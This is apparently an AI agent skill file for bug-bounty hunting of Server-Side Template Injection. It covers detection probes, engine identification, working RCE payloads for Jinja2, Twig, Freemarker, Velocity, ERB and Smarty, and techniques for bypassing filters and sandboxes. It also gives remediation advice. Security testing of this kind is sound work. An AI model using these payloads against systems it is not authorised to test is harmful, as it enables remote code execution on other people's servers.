---
name: bb-ssti
description: Hunt Server-Side Template Injection — polyglot detection, engine identification (Jinja2, Twig, Freemarker, Velocity, ERB, Handlebars, Smarty, Pug), sandbox-escape to RCE/file-read, blind/time-based SSTI, and filter/sandbox bypasses (attribute-access, string reconstruction, gadget chains). Use whenever the user mentions SSTI, template injection, {{7*7}}, Jinja2/Twig/Freemarker/Velocity/ERB, template engine RCE, or user input rendered in a server template.
---

# SSTI Hunter

SSTI = user input evaluated by a server template engine. Detection is cheap; escalation to RCE depends on the engine and its sandbox. Non-destructive proof: read a benign file or run `id`-class commands in a scoped test, never destructive payloads.

## Detect
- Polyglot probe: `${{<%[%'"}}%\` (triggers errors across engines).
- Math probe in each context: `{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`, `{7*7}` — `49` back = evaluated.
- Distinguish SSTI from XSS: `{{7*7}}` → `49` (server) vs reflected literally (not SSTI).

## Identify the engine
- `{{7*'7'}}` → `7777777` (Jinja2/Twig) vs `49` (others).
- Error messages, syntax that works (`{%...%}`, `#{...}`, `${...}`, `<%...%>`), and framework fingerprints narrow it down.

## Escalate (engine-specific RCE/file read)
- **Jinja2**: `{{cycler.__init__.__globals__.os.popen('id').read()}}` ; `{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}`.
- **Twig**: `{{['id']|filter('system')}}` ; `_self.env.registerUndefinedFilterCallback(...)`.
- **Freemarker**: `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}`.
- **Velocity**: `#set($e=...) ... .getRuntime().exec("id")`.
- **ERB**: `<%= \`id\` %>` ; **Smarty**: `{system('id')}` ; **Handlebars/Pug**: constructor-chain RCE.

## Filter / sandbox bypass
- **Attribute-access alternatives**: `request|attr('application')`, `['__cl'+'ass__']`, `|attr('\x5f\x5fclass\x5f\x5f')` to dodge literal `__class__`/`__globals__` filters.
- **String reconstruction**: build blocked words via concat, `chr()`, hex/unicode so `os`/`system` never appear verbatim.
- **Sandbox escape**: pivot via `cycler`, `joiner`, `namespace`, `lipsum.__globals__` (Jinja2) when `()`/dunders are partly filtered.
- **Blind SSTI**: confirm with a time delay or OOB callback when output is suppressed.
- **Context breakout**: close the surrounding tag/filter (`}}`, `%>`, `#end`) first; test both `{{ }}` and `${ }`.

## Workflow
1. Inject polyglot + math probes into every reflected field (names, subjects, templates, filenames, profile fields, PDF/email generators).
2. Confirm evaluation; identify the engine.
3. Escalate to RCE/file read with the engine payload; apply sandbox bypasses if filtered.
4. Prove non-destructively (`id`, read a benign file, or OOB for blind).

## Tooling
- `tplmap`/`SSTImap` for detection+exploitation; Burp for manual context work; `interactsh` for blind.

## Verdict + evidence
- Deliverable: the payload, the engine, and the command output / file contents (or OOB proof for blind).
- Severity: P1 for RCE; P2 for confirmed sandboxed execution / file read; P3 for evaluation without escalation.
- Remediation: never render user input as a template; use logic-less templates with sandboxing; pass user data as context variables, not template source.
